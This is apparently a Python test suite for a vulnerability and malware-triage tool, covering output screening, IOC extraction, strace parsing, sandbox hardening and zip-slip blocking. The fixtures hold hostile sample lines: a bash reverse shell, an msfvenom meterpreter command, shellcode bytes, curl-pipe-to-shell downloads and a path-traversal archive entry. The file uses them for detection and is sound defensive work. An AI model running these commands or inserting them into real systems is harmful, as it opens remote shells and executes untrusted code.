"""Dynamic analysis: anti-weaponization guardrails, malware triage, strace parsing,
the container sandbox (via an injectable fake runner), and pentest runtime observation."""

import os
import tempfile
import unittest
import zipfile

from vulnfind import safety
from vulnfind.detonate import (detonate, dynamic_findings, extract_iocs, file_type, entropy,
                               parse_strace, static_findings, strings)
from vulnfind.pentest import (PentestOptions, _is_external, _parse_proc_net, _safe_extract,
                              observe_runtime)
from vulnfind.sandbox import Sandbox, SandboxUnavailable, _BASE_ISOLATION, _UNTRUSTED_ISOLATION


class FakeRunner:
    """Scripted container backend: matches argv prefixes to canned (rc, out, err)."""

    def __init__(self, script):
        self.script = script          # list of (predicate, (rc, out, err))
        self.calls = []

    def __call__(self, cmd, timeout=None):
        self.calls.append(list(cmd))
        for pred, resp in self.script:
            if pred(cmd):
                return resp
        return (0, "", "")             # default: success, no output


def _has(*subs):
    return lambda cmd: all(any(s == c or s in c for c in cmd) for s in subs)


class SafetyTest(unittest.TestCase):
    def test_clean_remediation_is_untouched(self):
        ok = "## Fix\n```diff\n- os.system(cmd)\n+ subprocess.run([cmd], shell=False)\n```\n"
        self.assertEqual(safety.screen_output(ok), (ok, None))

    def test_weaponized_block_is_withheld(self):
        bad = "Try this:\n```sh\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n```\n"
        scrubbed, why = safety.screen_output(bad)
        self.assertIn("withheld", scrubbed)
        self.assertNotIn("/dev/tcp/10.0.0.1/4444", scrubbed)
        self.assertTrue(why)

    def test_markers(self):
        self.assertTrue(safety.looks_weaponized("msfvenom -p windows/meterpreter/reverse_tcp"))
        self.assertTrue(safety.looks_weaponized("unsigned char shellcode[] = {0x90,0x90,0x31,0xc0,0x50};"))
        self.assertIsNone(safety.looks_weaponized("use parameterized queries to fix the SQL injection"))

    def test_report_only_guard(self):
        safety.assert_report_only("describe what the sample does")  # fine
        with self.assertRaises(safety.WeaponizationRefused):
            safety.assert_report_only("please reconstruct the malware into a working copy")


class StaticTriageTest(unittest.TestCase):
    def test_file_typing_and_entropy(self):
        self.assertIn("ELF", file_type(b"\x7fELF\x02\x01\x01" + b"\x00" * 40))
        self.assertIn("PE", file_type(b"MZ\x90\x00" + b"\x00" * 40))
        self.assertIn("script", file_type(b"#!/bin/sh\necho hi\n"))
        self.assertLess(entropy(b"aaaaaaaaaaaaaaaa"), 1.0)
        self.assertGreater(entropy(bytes(range(256)) * 8), 7.5)

    def test_strings_includes_utf16(self):
        data = b"plainmarker\x00" + "widemarker".encode("utf-16-le")
        s = strings(data)
        self.assertIn("plainmarker", s)
        self.assertTrue(any("widemarker" in x for x in s))

    def test_ioc_extraction_filters_noise(self):
        text = ("reach http://evil.example-bad.top/g and 203.0.113.9 "
                "but ignore http://example.com/ok and schemas.android.com "
                "wallet 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa abc.onion")
        iocs = extract_iocs(text)
        self.assertIn("203.0.113.9", iocs.get("ipv4", []))
        self.assertTrue(any("evil.example-bad.top" in u for u in iocs.get("url", [])))
        self.assertFalse(any("example.com" in u for u in iocs.get("url", [])))
        self.assertIn("1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa", iocs.get("btc", []))

    def test_capability_signatures(self):
        body = (b"#!/bin/sh\ncurl http://1.2.3.4/x.sh | sh\n"
                b"crontab -e\nSetWindowsHookEx\nIsDebuggerPresent\n")
        findings, info = static_findings(body, "sample.sh")
        ids = {f.rule_id for f in findings}
        self.assertIn("MAL-SHELL-PIPE", ids)
        self.assertIn("MAL-PERSIST-CRON", ids)
        self.assertIn("MAL-KEYLOG", ids)
        self.assertIn("MAL-ANTI-ANALYSIS", ids)
        self.assertIn("MAL-INFO", ids)
        self.assertEqual(len(info["sha256"]), 64)


class StraceTest(unittest.TestCase):
    TRACE = (
        'execve("/tmp/run/sample", ["sample"], 0x7f) = 0\n'
        'openat(AT_FDCWD, "/etc/cron.d/evil", O_WRONLY|O_CREAT, 0644) = 3\n'
        'openat(AT_FDCWD, "/tmp/run/out.dat", O_WRONLY|O_CREAT, 0644) = 4\n'
        'connect(5, {sa_family=AF_INET, sin_port=htons(4444), sin_addr=inet_addr("10.0.0.1")}, 16) = -1 ENETUNREACH\n'
        'execve("/bin/sh", ["sh", "-c", "wget http://x"], 0x7f) = 0\n'
        'unlink("/tmp/run/sample") = 0\n'
        'ptrace(PTRACE_TRACEME) = 0\n')

    def test_parse(self):
        b = parse_strace(self.TRACE)
        self.assertIn("/bin/sh -c wget http://x", b["exec"])
        self.assertIn("/etc/cron.d/evil", b["write"])
        self.assertIn("10.0.0.1:4444", b["connect"])
        self.assertIn("/tmp/run/sample", b["unlink"])
        self.assertTrue(b["ptrace"])

    def test_dynamic_findings_mapping(self):
        ids = {f.rule_id for f in dynamic_findings(parse_strace(self.TRACE))}
        self.assertIn("MAL-RUN-PERSIST", ids)    # wrote to /etc/cron.d
        self.assertIn("MAL-RUN-NETWORK", ids)    # connect attempt
        self.assertIn("MAL-RUN-DELETE", ids)     # unlink
        self.assertIn("MAL-RUN-ANTIDEBUG", ids)  # ptrace
        self.assertIn("MAL-RUN-SPAWN", ids)


class SandboxTest(unittest.TestCase):
    def test_ensure_picks_backend(self):
        r = FakeRunner([(_has("version"), (0, "27.0", ""))])
        self.assertEqual(Sandbox(runner=r).ensure(), "docker")

    def test_ensure_raises_when_no_daemon(self):
        r = FakeRunner([(_has("version"), (1, "", "cannot connect"))])
        with self.assertRaises(SandboxUnavailable):
            Sandbox(runner=r).ensure()

    def test_untrusted_run_is_hardened(self):
        r = FakeRunner([(_has("version"), (0, "27", "")), (_has("run"), (0, "cid\n", ""))])
        sb = Sandbox(runner=r)
        sb.run_detached("img", name="c1", publish=(5000, 8000), untrusted=True)
        runcmd = next(c for c in r.calls if "run" in c)
        for flag in ("--cap-drop", "--security-opt", "--network", "--read-only"):
            self.assertIn(flag, runcmd)
        self.assertIn("none", runcmd)                       # no network for untrusted
        self.assertNotIn("-p", runcmd)                      # untrusted never publishes a port

    def test_trusted_run_publishes_loopback_only(self):
        r = FakeRunner([(_has("version"), (0, "27", "")), (_has("run"), (0, "cid\n", ""))])
        Sandbox(runner=r).run_detached("img", name="c2", publish=(5000, 8000), untrusted=False)
        runcmd = next(c for c in r.calls if "run" in c)
        self.assertIn("127.0.0.1:5000:8000", runcmd)
        self.assertNotIn("none", runcmd)

    def test_run_blocking_mounts_readonly_and_cleanup(self):
        r = FakeRunner([(_has("version"), (0, "27", "")), (_has("run"), (0, "trace", ""))])
        sb = Sandbox(runner=r)
        rc, out, _ = sb.run_blocking("harness", ["sh", "-c", "x"], mounts=[("/host/s", "/work/in/sample")])
        self.assertEqual((rc, out), (0, "trace"))
        runcmd = next(c for c in r.calls if "run" in c)
        self.assertTrue(any(c.endswith("/work/in/sample:ro") for c in runcmd))
        for flag in _UNTRUSTED_ISOLATION:
            if flag.startswith("--"):
                self.assertIn(flag, runcmd)


class FakeSandbox:
    """Minimal stand-in exposing just what observe_runtime calls."""
    def __init__(self, responses):
        self.responses = responses

    def container_exec(self, name, cmd, timeout=60):
        key = " ".join(cmd)
        for pat, resp in self.responses.items():
            if pat in key:
                return resp
        return (1, "", "")


class ObserveRuntimeTest(unittest.TestCase):
    def test_proc_net_parsing(self):
        # remote 0100007F:1F90 = 127.0.0.1:8080 (loopback), 09700CCB:0050 = 203.0.113.9:80
        rows = _parse_proc_net(
            "  sl local rem st\n"
            "  0: 0100007F:0050 097100CB:0050 01\n"
            "  1: 0100007F:1F90 0100007F:1F91 0A\n")
        self.assertIn(("203.0.113.9", 80, "ESTABLISHED"), rows)
        self.assertTrue(_is_external("203.0.113.9"))
        self.assertFalse(_is_external("127.0.0.1"))
        self.assertFalse(_is_external("10.1.2.3"))

    def test_observe_runtime_findings(self):
        sb = FakeSandbox({
            "id -u": (0, "0\n", ""),
            "/proc/net/tcp": (0, "  0: 0100007F:0050 09700CCB:1BB 01\n", ""),
            "env": (0, "PATH=/bin\nAWS_SECRET_ACCESS_KEY=AKIAsupersecretvalue\n", ""),
        })
        ids = {f.rule_id for f in observe_runtime(sb, "c")}
        self.assertIn("PENTEST-RUNS-AS-ROOT", ids)
        self.assertIn("PENTEST-EGRESS", ids)
        self.assertIn("PENTEST-SECRET-ENV", ids)


class ArchiveTest(unittest.TestCase):
    def test_safe_extract_blocks_zip_slip(self):
        with tempfile.TemporaryDirectory() as d:
            zpath = os.path.join(d, "evil.zip")
            with zipfile.ZipFile(zpath, "w") as z:
                z.writestr("../../escape.txt", "x")
            dest = os.path.join(d, "out")
            os.makedirs(dest)
            with self.assertRaises(ValueError):
                _safe_extract(zpath, dest)

    def test_safe_extract_ok(self):
        with tempfile.TemporaryDirectory() as d:
            zpath = os.path.join(d, "ok.zip")
            with zipfile.ZipFile(zpath, "w") as z:
                z.writestr("app/index.js", "console.log(1)")
            dest = os.path.join(d, "out")
            os.makedirs(dest)
            _safe_extract(zpath, dest)
            self.assertTrue(os.path.exists(os.path.join(dest, "app", "index.js")))


class DetonateIntegrationTest(unittest.TestCase):
    def test_static_only_no_execution(self):
        with tempfile.TemporaryDirectory() as d:
            sample = os.path.join(d, "s.sh")
            with open(sample, "w") as fh:
                fh.write("#!/bin/sh\ncurl http://1.2.3.4/a | sh\n")
            res = detonate(sample, run=False)
            self.assertEqual(res.scanners, ["detonate"])
            self.assertIn("MAL-SHELL-PIPE", {f.rule_id for f in res.findings})

    def test_run_uses_sandbox_and_reports_behaviour(self):
        with tempfile.TemporaryDirectory() as d:
            sample = os.path.join(d, "s.elf")
            with open(sample, "wb") as fh:
                fh.write(b"\x7fELF" + b"\x00" * 64)
            trace = ('execve("/tmp/run/sample", ["sample"], 0) = 0\n'
                     'connect(3, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("8.8.8.8")}, 16) = -1\n')
            r = FakeRunner([
                (_has("version"), (0, "27", "")),
                (_has("image", "inspect"), (0, "ok", "")),   # harness already built
                (_has("run"), (0, trace, "")),
            ])
            res = detonate(sample, run=True, sandbox=Sandbox(runner=r))
            self.assertIn("MAL-RUN-NETWORK", {f.rule_id for f in res.findings})


if __name__ == "__main__":
    unittest.main()
